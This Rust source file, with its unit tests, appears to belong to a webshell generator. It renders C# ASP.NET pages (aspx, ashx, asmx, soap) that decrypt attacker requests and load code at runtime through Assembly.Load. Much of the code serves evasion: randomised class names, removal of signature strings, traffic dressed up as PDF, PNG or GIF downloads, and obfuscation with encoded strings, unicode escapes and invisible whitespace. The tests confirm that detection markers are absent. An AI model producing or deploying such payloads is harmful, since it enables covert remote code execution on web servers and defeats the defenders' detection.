fn build_class_members(class_name: &str, inputs: &C2Inputs, container: &str) -> Result<String> {
    let soap = matches!(container, "asmx" | "soap");
    let methods = build_step_methods(inputs)?;
    let req_dec = build_request_decrypt(inputs)?;
    let resp_enc = build_response_encrypt(inputs)?;
    let dispatch_fn = unique_cs_ident(&mut vec![class_name.to_string()]);
    let magic = ws_traffic::payload_frame_magic(&inputs.keys.bind_key);
    let loader = build_runtime_loader(class_name, &dispatch_fn, magic);
    let mut code = String::new();
    code.push_str(&loader);
    code.push('\n');
    code.push_str(&methods);
    code.push('\n');

    if soap {
        let req_channel = build_soap_request_channel(inputs)?;
        if !matches!(inputs.spec.response_channel, ResponseChannelKind::Body) {
            return Err(WsError::Generator(
                "C# ASMX/SOAP container only supports body response channel".to_string(),
            ));
        }
        let (prefix, suffix) = channel_start_end(inputs);
        code.push_str("public static string ServeSoap(HttpContext Context, string input){\n");
        code.push_str("  try {\n");
        code.push_str(
            "    byte[] rawBody = Convert.FromBase64String(input == null ? \"\" : input);\n",
        );
        code.push_str(&req_channel);
        code.push_str(&req_dec);
        code.push_str(&format!(
            "    byte[] responseData = {}(requestData);\n",
            dispatch_fn
        ));
        code.push_str("    if (responseData == null) return \"\";\n");
        code.push_str(&resp_enc);
        code.push_str(&wrap_channel_code(inputs));
        code.push_str("    System.IO.MemoryStream _outBody = new System.IO.MemoryStream();\n");
        if !prefix.is_empty() {
            code.push_str(&format!(
                "    _outBody.Write({}, 0, {});\n",
                cs_bytes(&prefix),
                prefix.len()
            ));
        }
        code.push_str(
            "    if (responseData != null) _outBody.Write(responseData, 0, responseData.Length);\n",
        );
        if !suffix.is_empty() {
            code.push_str(&format!(
                "    _outBody.Write({}, 0, {});\n",
                cs_bytes(&suffix),
                suffix.len()
            ));
        }
        code.push_str("    return Convert.ToBase64String(_outBody.ToArray());\n");
        code.push_str("  } catch (Exception) { return \"\"; }\n");
        code.push_str("}\n");
    } else {
        let req_channel = build_http_request_channel(inputs)?;
        let resp_headers = build_response_headers(inputs);
        code.push_str("public static void Serve(HttpContext Context){\n");
        code.push_str("  HttpRequest Request = Context.Request;\n");
        code.push_str("  HttpResponse Response = Context.Response;\n");
        code.push_str("  try {\n");
        code.push_str(&req_channel);
        code.push_str(&req_dec);
        code.push_str(&format!(
            "    byte[] responseData = {}(requestData);\n",
            dispatch_fn
        ));
        code.push_str("    if (responseData == null) return;\n");
        code.push_str(&resp_enc);
        code.push_str("    Response.Clear();\n");
        code.push_str(&resp_headers);
        match &inputs.spec.response_channel {
            ResponseChannelKind::Body => {
                let (prefix, suffix) = channel_start_end(inputs);
                match profile_content_type(inputs) {
                    Some(ct) => {
                        code.push_str(&format!("    Response.ContentType = \"{}\";\n", cstr(&ct)))
                    }
                    None => {
                        code.push_str("    Response.ContentType = \"application/octet-stream\";\n")
                    }
                }
                if !prefix.is_empty() {
                    code.push_str(&format!(
                        "    Response.BinaryWrite({});\n",
                        cs_bytes(&prefix)
                    ));
                }
                code.push_str(&wrap_channel_code(inputs));
                code.push_str(
                    "    if (responseData != null) Response.BinaryWrite(responseData);\n",
                );
                if !suffix.is_empty() {
                    code.push_str(&format!(
                        "    Response.BinaryWrite({});\n",
                        cs_bytes(&suffix)
                    ));
                }
                code.push_str("    Response.Flush();\n");
            }
            ResponseChannelKind::Header(name) => {
                code.push_str(&wrap_channel_code(inputs));
                code.push_str(&format!(
                    "    Response.AddHeader(\"{}\", System.Text.Encoding.GetEncoding(\"ISO-8859-1\").GetString(responseData));\n",
                    cstr(name)
                ));
                code.push_str("    Response.Flush();\n");
            }
            ResponseChannelKind::Cookie(name) => {
                code.push_str(&wrap_channel_code(inputs));
                code.push_str(&format!(
                    "    Response.AddHeader(\"Set-Cookie\", \"{}=\" + PercentEncode(responseData) + \"; Path=/\");\n",
                    cstr(name)
                ));
                code.push_str("    Response.Flush();\n");
            }
        }
        code.push_str("  } catch (Exception) { }\n");
        code.push_str("}\n");
    }
    let helpers = build_cs_helpers(&code);
    let mut full = String::new();
    full.push_str(&helpers);
    if !helpers.is_empty() {
        full.push('\n');
    }
    full.push_str(&code);
    Ok(full)
}

fn random_class_name() -> String {
    use rand::Rng;
    const FIRST: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZ";
    const REST: &[u8] = b"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
    let mut rng = rand::thread_rng();
    let len = rng.gen_range(10..=14);
    let mut s = String::with_capacity(len);
    s.push(FIRST[rng.gen_range(0..FIRST.len())] as char);
    for _ in 1..len {
        s.push(REST[rng.gen_range(0..REST.len())] as char);
    }
    s
}

fn render_container(container: &str, class_name: &str, method_name: &str, members: &str) -> String {
    match container {
        "aspx" => format!(
            "<%@ Page Language=\"C#\" %>\n<script runat=\"server\">\npublic static class {class_name} {{\n{members}\n}}\n</script>\n<% try {{ {class_name}.Serve(HttpContext.Current); }} catch (Exception) {{ }} %>\n",
            class_name = class_name,
            members = members
        ),
        "ashx" => format!(
            "<%@ WebHandler Language=\"C#\" Class=\"{class_name}\" %>\nusing System;\nusing System.Web;\npublic class {class_name} : System.Web.IHttpHandler {{\n    public bool IsReusable {{ get {{ return true; }} }}\n{members}\n    public void ProcessRequest(HttpContext Context) {{ Serve(Context); }}\n}}\n",
            class_name = class_name,
            members = members
        ),
        "asmx" => format!(
            "<%@ WebService Language=\"C#\" Class=\"{class_name}\" %>\nusing System;\nusing System.Web;\nusing System.Web.Services;\npublic class {class_name} : System.Web.Services.WebService {{\n{members}\n    [WebMethod(EnableSession = true)]\n    public string {method_name}(string {method_name}) {{\n        try {{ return ServeSoap(Context, {method_name}); }} catch (Exception) {{ return \"\"; }}\n    }}\n}}\n",
            class_name = class_name,
            method_name = method_name,
            members = members
        ),
        _ => format!(
            "<%@ WebService Language=\"C#\" Class=\"{class_name}\" %>\nusing System;\nusing System.Web;\nusing System.Web.Services;\n[Serializable]\npublic class {class_name} : System.Web.Services.WebService {{\n{members}\n    [WebMethod(EnableSession = true)]\n    public string {method_name}(string {method_name}) {{\n        try {{ return ServeSoap(Context, {method_name}); }} catch (Exception) {{ return \"\"; }}\n    }}\n}}\n",
            class_name = class_name,
            method_name = method_name,
            members = members
        ),
    }
}

/// Render a C# payload for `container` (`aspx` | `ashx` | `asmx` | `soap`).
pub fn render_csharp_payload(
    container: &str,
    profile: Option<&C2Profile>,
    req_chain: &str,
    resp_chain: &str,
    user_key: &str,
    user_bind_key: &str,
    filename: Option<&str>,
) -> Result<GenerateOutput> {
    render_csharp_payload_with_options(
        container,
        profile,
        req_chain,
        resp_chain,
        user_key,
        user_bind_key,
        None,
        filename,
    )
}

/// Render a C# payload with optional Glutton-style C# obfuscation options.
#[allow(clippy::too_many_arguments)]
pub fn render_csharp_payload_with_options(
    container: &str,
    profile: Option<&C2Profile>,
    req_chain: &str,
    resp_chain: &str,
    user_key: &str,
    user_bind_key: &str,
    obfuscate: Option<&crate::obfuscate::CSharpObfuscateOptions>,
    filename: Option<&str>,
) -> Result<GenerateOutput> {
    let ext = container
        .trim()
        .trim_start_matches('.')
        .to_ascii_lowercase();
    if !matches!(ext.as_str(), "aspx" | "ashx" | "asmx" | "soap") {
        return Err(WsError::Generator(format!(
            "unsupported C# container: {container} (expected aspx/ashx/asmx/soap)"
        )));
    }
    let inputs = match profile {
        Some(p) => build_profile_inputs(p, user_key, user_bind_key)?,
        None => build_simple_inputs(req_chain, resp_chain, user_key, user_bind_key)?,
    };
    check_supported_steps(&inputs.req_steps, "request chain")?;
    check_supported_steps(&inputs.resp_steps, "response chain")?;
    let class_name = random_class_name();
    let method_name = ws_traffic::soap_method_name(&inputs.keys.bind_key);
    let mut members = build_class_members(&class_name, &inputs, &ext)?;
    if let Some(opts) = obfuscate {
        members = crate::obfuscate::obfuscate_csharp(&members, opts);
    }
    for needle in ["{{", "<%", "%>"] {
        if let Some(pos) = members.find(needle) {
            let lo = pos.saturating_sub(60);
            let hi = (pos + 60).min(members.len());
            return Err(WsError::Generator(format!(
                "generated C# code contains template delimiter {needle}: ...{}...",
                &members[lo..hi]
            )));
        }
    }
    if let Some(pos) = members.to_ascii_lowercase().find("wsnext") {
        let lo = pos.saturating_sub(40);
        let hi = (pos + 40).min(members.len());
        return Err(WsError::Generator(format!(
            "generated C# code contains forbidden signature: ...{}...",
            &members[lo..hi]
        )));
    }
    let rendered = render_container(&ext, &class_name, &method_name, &members);
    let mut bytes = rendered.into_bytes();
    // ASP.NET compiles ASPX/ASHX/ASMX source in the machine's ANSI codepage unless a
    // UTF-8 BOM is present, which would corrupt raw Unicode whitespace escapes.
    if bytes.iter().any(|b| *b >= 0x80) && !bytes.starts_with(&[0xEF, 0xBB, 0xBF]) {
        let mut with_bom = Vec::with_capacity(bytes.len() + 3);
        with_bom.extend_from_slice(&[0xEF, 0xBB, 0xBF]);
        with_bom.extend_from_slice(&bytes);
        bytes = with_bom;
    }
    let out_name = filename
        .map(str::to_string)
        .unwrap_or_else(|| format!("server.{ext}"));
    Ok(GenerateOutput {
        bytes,
        filename: out_name,
        warnings: Vec::new(),
        info: Vec::new(),
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use ws_traffic::C2Profile;

    const PROFILE_YAML: &str = r#"name: default_json
requestEncryptionChain: "xor->gzip->base64->json"
responseDecryptionChain: "xor->gzip->base64->json"
request:
  requestMethod: POST
  requestHeaders:
    Content-Type: application/json
  requestBody: "@@@CHANNEL"
response:
  responseCode: 200
  responseBody: "@@@CHANNEL"
"#;

    #[test]
    fn generates_all_four_containers_from_profile() {
        let profile = C2Profile::parse("default_json", PROFILE_YAML).unwrap();
        for (container, needle) in [
            ("aspx", "<%@ Page Language=\"C#\" %>"),
            ("ashx", "<%@ WebHandler Language=\"C#\""),
            ("asmx", "<%@ WebService Language=\"C#\""),
            ("soap", "<%@ WebService Language=\"C#\""),
        ] {
            let out = render_csharp_payload(
                container,
                Some(&profile),
                "",
                "",
                "689d8c242be5f6f0",
                "wsnext-bind-key!",
                None,
            )
            .unwrap_or_else(|e| panic!("{container}: {e}"));
            let text = String::from_utf8(out.bytes).unwrap();
            assert!(text.contains(needle), "{container} missing header");
            assert!(
                text.contains("System.Reflection.Assembly.Load"),
                "{container} missing loader"
            );
            assert!(text.contains("Serve"), "{container} missing Serve");
            assert!(
                !text.contains("<%@ Import Namespace"),
                "{container} should not emit ASPX Import Namespace directives"
            );
            for unused_using in [
                "using System.IO;",
                "using System.IO.Compression;",
                "using System.Reflection;",
                "using System.Text;",
                "using System.Collections.Generic;",
            ] {
                assert!(
                    !text.contains(unused_using),
                    "{container} still emits redundant using: {unused_using}"
                );
            }
            let magic = ws_traffic::payload_frame_magic("wsnext-bind-key!");
            let magic_check = format!(
                "(requestData[0] & 0xff) == 0x{:02x} && (requestData[1] & 0xff) == 0x{:02x} && (requestData[2] & 0xff) == 0x{:02x} && (requestData[3] & 0xff) == 0x{:02x}",
                magic[0], magic[1], magic[2], magic[3]
            );
            assert!(
                text.contains(&magic_check),
                "{container} missing bind-key-derived bootstrap magic check"
            );
            for forbidden in [
                "WSN1",
                "WSNC",
                "Relay",
                "Runtime",
                "Dispatch",
                "WsDispatchFn",
            ] {
                assert!(
                    !text.contains(forbidden),
                    "{container} payload still contains signature marker: {forbidden}"
                );
            }
            assert!(
                text.len() < 20_000,
                "{container} payload too large (runtime embedded?): {} bytes",
                text.len()
            );
            for unused in ["GifLzwEncode", "PngChunk", "PdfWrite", "FormFieldBytes"] {
                assert!(
                    !text.contains(unused),
                    "{container} emitted unused helper: {unused}"
                );
            }
            assert!(
                text.contains("Gunzip("),
                "{container} missing bootstrap gunzip"
            );
            assert!(
                text.contains("public static byte[] xor(byte[] data)"),
                "{container} missing xor"
            );
            assert!(
                text.contains("jsonDecode"),
                "{container} missing json chain"
            );
            if container == "asmx" || container == "soap" {
                assert!(
                    text.contains("public string op_") && text.contains("(string op_"),
                    "{container} missing WebMethod"
                );
            }
            assert!(!text.contains("{{"), "{container} unresolved template");
            assert_eq!(out.filename, format!("server.{container}"));
        }
    }

    #[test]
    fn soap_wraps_body_and_asmx_plain_does_not() {
        let profile = C2Profile::parse("default_json", PROFILE_YAML).unwrap();
        let asmx = String::from_utf8(
            render_csharp_payload("asmx", Some(&profile), "", "", "k", "b", None)
                .unwrap()
                .bytes,
        )
        .unwrap();
        let aspx = String::from_utf8(
            render_csharp_payload("aspx", Some(&profile), "", "", "k", "b", None)
                .unwrap()
                .bytes,
        )
        .unwrap();
        assert!(asmx.contains("Convert.FromBase64String(input == null"));
        assert!(asmx.contains("ServeSoap(Context"));
        assert!(!aspx.contains("ServeSoap"));
        assert!(aspx.contains("Response.BinaryWrite(responseData)"));
    }

    #[test]
    fn supports_simple_chain_without_profile() {
        let out = render_csharp_payload(
            "ashx",
            None,
            "xor",
            "xor",
            "key1234567890abcd",
            "bind",
            None,
        )
        .unwrap();
        let text = String::from_utf8(out.bytes).unwrap();
        assert!(text.contains("public static byte[] xor(byte[] data)"));
        assert!(text.contains("requestData = xor(requestData);"));
        assert!(text.contains("responseData = xor(responseData);"));
    }

    #[test]
    fn rejects_unsupported_container_and_carrier() {
        let profile = C2Profile::parse("default_json", PROFILE_YAML).unwrap();
        assert!(render_csharp_payload("php", Some(&profile), "", "", "k", "b", None).is_err());
        let header_profile = C2Profile::parse(
            "hdr",
            r#"name: hdr
requestEncryptionChain: "base64"
responseDecryptionChain: "base64"
request:
  requestMethod: POST
  requestHeaders:
    X-Data: "@@@CHANNEL"
  requestBody: ""
response:
  responseCode: 200
  responseBody: "@@@CHANNEL"
"#,
        )
        .unwrap();
        assert!(
            render_csharp_payload("asmx", Some(&header_profile), "", "", "k", "b", None).is_err()
        );
    }
    const STEGO_PDF_YAML: &str = r#"name: pdfstream_stego
supportPayload:
  - java
  - dotnet
requestEncryptionChain: "aes128->hex"
responseDecryptionChain: "base64->pdfstream"
staticVars:
  aes128Key: "d2f6a8b4c0e91537"
request:
  requestMethod: POST
  requestBodyEnum: RAW
  requestHeaders:
    Content-Type: "application/json;charset=UTF-8"
  requestBody: '{"reportId":"RPT-2026-1224-001","digest":"@@@CHANNEL"}'
response:
  responseCode: 200
  responseBody: "@@@CHANNEL"
  responseHeaders:
    Content-Type: "application/pdf"
    Content-Disposition: "attachment; filename=\"report.pdf\""
coreConfig:
  enabledErrRetry: true
  errRetryNum: 5
"#;

    #[test]
    fn pdf_stego_profile_has_no_password_and_sets_pdf_content_type() {
        let profile = C2Profile::parse("pdfstream_stego", STEGO_PDF_YAML).unwrap();
        for (container, needle) in [
            ("aspx", "Response.ContentType = \"application/pdf\";"),
            ("ashx", "Response.ContentType = \"application/pdf\";"),
        ] {
            let text = String::from_utf8(
                render_csharp_payload(
                    container,
                    Some(&profile),
                    "",
                    "",
                    "689d8c242be5f6f0",
                    "pass123456",
                    None,
                )
                .unwrap()
                .bytes,
            )
            .unwrap();
            assert!(
                text.contains(needle),
                "{container}: missing pdf content type"
            );
            assert!(
                text.contains("Content-Disposition"),
                "{container}: missing disposition"
            );
            assert!(
                text.contains("StripBetween(requestData")
                    && text.contains("123,34,114,101,112,111,114,116,73,100"),
                "{container}: missing business request envelope"
            );
            assert!(
                !text.contains("pass123456"),
                "{container}: password leaked into payload"
            );
            assert!(
                !text.to_ascii_lowercase().contains("wsnext"),
                "{container}: wsnext signature"
            );
            assert!(
                text.contains("b64ToPdfStream") || text.contains("pdfEncode"),
                "{container}: missing pdf chain"
            );
        }
    }

    #[test]
    fn stego_png_gif_profiles_set_image_content_types() {
        for (chain, resp_chain, ctype, body) in [
            (
                "xor->base64",
                "base64->pngidat",
                "image/png",
                r#"{"imageData":"@@@CHANNEL"}"#,
            ),
            ("xor->hex", "base64->gifdata", "image/gif", "@@@CHANNEL"),
        ] {
            let yaml = format!(
                "name: s\nrequestEncryptionChain: \"{chain}\"\nresponseDecryptionChain: \"{resp_chain}\"\nstaticVars:\n  xorKey: \"a7c3e9f1b5d20468\"\nrequest:\n  requestMethod: POST\n  requestBody: '{}'\nresponse:\n  responseCode: 200\n  responseBody: \"@@@CHANNEL\"\n  responseHeaders:\n    Content-Type: \"{ctype}\"\n",
                body
            );
            let profile = C2Profile::parse("s", &yaml).unwrap();
            for container in ["aspx", "ashx"] {
                let text = String::from_utf8(
                    render_csharp_payload(
                        container,
                        Some(&profile),
                        "",
                        "",
                        "k",
                        "pass123456",
                        None,
                    )
                    .unwrap()
                    .bytes,
                )
                .unwrap();
                assert!(
                    text.contains(&format!("Response.ContentType = \"{ctype}\";")),
                    "{container} {ctype} missing"
                );
                assert!(!text.contains("pass123456"), "{container} password leaked");
            }
        }
    }

    #[test]
    fn csharp_obfuscation_applies_glutton_style_transforms() {
        use crate::obfuscate::{CSharpObfuscateOptions, CSharpUnicodeCase};
        let profile = C2Profile::parse("default_json", PROFILE_YAML).unwrap();
        let opts = CSharpObfuscateOptions {
            strings: true,
            identifiers: true,
            invisible: true,
            unicode_case: CSharpUnicodeCase::Upper,
            comments: true,
        };
        for container in ["aspx", "ashx", "asmx", "soap"] {
            let out = render_csharp_payload_with_options(
                container,
                Some(&profile),
                "",
                "",
                "689d8c242be5f6f0",
                "wsnext-bind-key!",
                Some(&opts),
                None,
            )
            .unwrap();
            let text = String::from_utf8(out.bytes).unwrap();
            assert!(
                text.contains(
                    "System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String(\""
                ),
                "{container} missing string decode wrapper"
            );
            assert!(text.contains(".Replace(\""), "{container} missing replace");
            assert!(
                text.contains("\\u0053"),
                "{container} missing unicode identifier escapes"
            );
            assert!(text.contains("/*"), "{container} missing random comments");
            assert!(
                text.chars()
                    .any(|c| matches!(c, '\u{00A0}' | '\u{2000}' | '\u{2003}' | '\u{3000}')),
                "{container} missing invisible unicode whitespace"
            );
            assert!(
                !text.contains("wsnext-bind-key!"),
                "{container} bind key leaked"
            );
            assert!(
                !text.to_ascii_lowercase().contains("wsnext"),
                "{container} contains wsnext"
            );
        }
    }

    #[test]
    fn generated_jsp_and_csharp_never_contain_wsnext_signature() {
        let profile = C2Profile::parse("pdfstream_stego", STEGO_PDF_YAML).unwrap();
        for container in ["aspx", "ashx", "asmx", "soap"] {
            let text = String::from_utf8(
                render_csharp_payload(
                    container,
                    Some(&profile),
                    "",
                    "",
                    "key",
                    "wsnext-bind-key!",
                    None,
                )
                .unwrap()
                .bytes,
            )
            .unwrap();
            assert!(
                !text.to_ascii_lowercase().contains("wsnext"),
                "{container} contains wsnext"
            );
        }
    }
}
